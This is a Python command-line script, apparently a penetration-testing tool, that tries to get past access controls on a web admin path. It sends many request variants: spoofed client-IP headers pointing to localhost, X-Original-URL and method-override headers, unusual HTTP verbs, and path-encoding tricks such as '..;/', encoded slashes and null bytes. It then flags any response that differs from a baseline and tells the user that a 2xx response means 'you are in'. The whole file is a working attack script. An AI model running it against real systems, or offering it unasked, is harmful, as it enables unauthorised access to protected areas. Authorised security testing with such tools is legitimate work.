#!/usr/bin/env python3
"""Try the classic access-control bypasses: spoofed IP headers, verb tampering,
path normalisation tricks, and header-based URL overrides.

  python bypass_tester.py http://t.tld/admin --cookie "session=abc"
  python bypass_tester.py http://t.tld/admin --admin-path /admin --show
"""
import argparse
import hashlib
import sys
from urllib.parse import urlparse

import requests

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

IP_HEADERS = [
    "X-Forwarded-For",
    "X-Real-IP",
    "X-Originating-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "X-Client-IP",
    "X-Host",
    "True-Client-IP",
    "CF-Connecting-IP",
    "Fastly-Client-IP",
]

URL_HEADERS = ["X-Original-URL", "X-Rewrite-URL", "X-Forwarded-Prefix", "X-Original-Host"]

VERBS = ["GET", "POST", "HEAD", "OPTIONS", "PUT", "PATCH", "DELETE", "TRACE"]


def parse_cookie(raw):
    jar = {}
    for part in (raw or "").split(";"):
        if "=" in part:
            key, value = part.split("=", 1)
            jar[key.strip()] = value.strip()
    return jar


def parse_headers(items):
    headers = {}
    for item in items or []:
        if ":" in item:
            key, value = item.split(":", 1)
            headers[key.strip()] = value.strip()
    return headers


def fingerprint(response):
    return response.status_code, len(response.content), hashlib.sha1(response.content).hexdigest()[:10]


def main():
    ap = argparse.ArgumentParser(description="Header / verb / path access-control bypass tester")
    ap.add_argument("url")
    ap.add_argument("--admin-path", default="/admin", help="path to try via X-Original-URL etc.")
    ap.add_argument("--cookie")
    ap.add_argument("-H", "--header", action="append", metavar="K: V")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--show", action="store_true", help="print body snippet on differences")
    args = ap.parse_args()

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (bypass)"})
    session.headers.update(parse_headers(args.header))
    if args.cookie:
        session.cookies.update(parse_cookie(args.cookie))

    parsed = urlparse(args.url)
    origin = f"{parsed.scheme}://{parsed.netloc}"
    path = parsed.path or "/"
    query = f"?{parsed.query}" if parsed.query else ""

    def send(label, method="GET", url=None, headers=None):
        target = url or args.url
        try:
            response = session.request(
                method, target, headers=headers or {},
                timeout=args.timeout, allow_redirects=False,
            )
            return label, method, target, response
        except requests.RequestException as exc:
            return label, method, target, exc

    _, _, _, base_response = send("baseline")
    if isinstance(base_response, Exception):
        sys.exit(f"baseline failed: {base_response}")
    base = fingerprint(base_response)
    print(f"baseline: {base[0]} {base[1]} bytes sha={base[2]}  ({args.url})\n")

    cases = [("baseline", "GET", args.url, {})]

    for header in IP_HEADERS:
        cases.append((f"{header}: 127.0.0.1", "GET", args.url, {header: "127.0.0.1"}))
        cases.append((f"{header}: localhost", "GET", args.url, {header: "localhost"}))

    cases.append(("Forwarded: for=127.0.0.1", "GET", args.url, {"Forwarded": "for=127.0.0.1;proto=http;host=localhost"}))
    cases.append(("X-Forwarded-Host: localhost", "GET", args.url, {"X-Forwarded-Host": "localhost"}))
    cases.append(("X-Forwarded-Proto: https", "GET", args.url, {"X-Forwarded-Proto": "https"}))
    cases.append(("Referer: origin", "GET", args.url, {"Referer": origin + "/"}))
    cases.append(("Origin: origin", "GET", args.url, {"Origin": origin}))

    for header in URL_HEADERS:
        cases.append((f"{header}: {args.admin_path}", "GET", args.url, {header: args.admin_path}))

    cases.append(("X-HTTP-Method-Override: GET", "POST", args.url, {"X-HTTP-Method-Override": "GET"}))
    cases.append(("X-Method-Override: GET", "POST", args.url, {"X-Method-Override": "GET"}))

    for verb in VERBS:
        cases.append((f"verb {verb}", verb, args.url, {}))

    variants = [
        ("trailing slash", path + "/"),
        ("double slash", "//" + path.lstrip("/")),
        ("dot segment", "/./" + path.lstrip("/")),
        ("trailing dot", path.rstrip("/") + "/."),
        ("dotdot semicolon", path.rstrip("/") + "/..;/"),
        ("semicolon", path.rstrip("/") + ";"),
        ("encoded slash", path.replace("/", "%2f")),
        ("encoded dot", path.replace(".", "%2e")),
        ("upper case", path.upper()),
        ("trailing space", path + "%20"),
        ("trailing ?", path + "?"),
        ("json suffix", path.rstrip("/") + ".json"),
        ("null byte", path.rstrip("/") + "%00"),
        ("double encoded dot", path.replace(".", "%252e")),
    ]
    for label, variant in variants:
        if variant.startswith("/"):
            cases.append((label, "GET", origin + variant + query, {}))
        else:
            cases.append((label, "GET", origin + "/" + variant + query, {}))

    print(f"{'variant':<38} {'verb':<8} {'status':<7} {'bytes':<8} note")
    flagged = []
    for label, method, url, headers in cases:
        _, _, _, response = send(label, method, url, headers)
        if isinstance(response, Exception):
            print(f"{label:<38} {method:<8} ERR     -        {str(response)[:50]}")
            continue
        fp = fingerprint(response)
        note = ""
        if fp != base:
            note = "DIFF"
            if 200 <= fp[0] < 300:
                note = "DIFF 2xx"
            flagged.append((label, method, url, response))
        print(f"{label:<38} {method:<8} {fp[0]:<7} {fp[1]:<8} {note}")

    if flagged and args.show:
        print()
        for label, method, url, response in flagged[:8]:
            print(f"--- {label} | {method} {url} | {response.status_code} ---")
            print("  " + " ".join(response.text.split())[:300] + "\n")

    print("\nDIFF rows are your leads. 2xx on a bypass = you are in; 403/401 with different body = filtered, keep digging.")
    print("Also check: role/isAdmin in cookies + localStorage, and whether the check lives in JS only.")


if __name__ == "__main__":
    main()
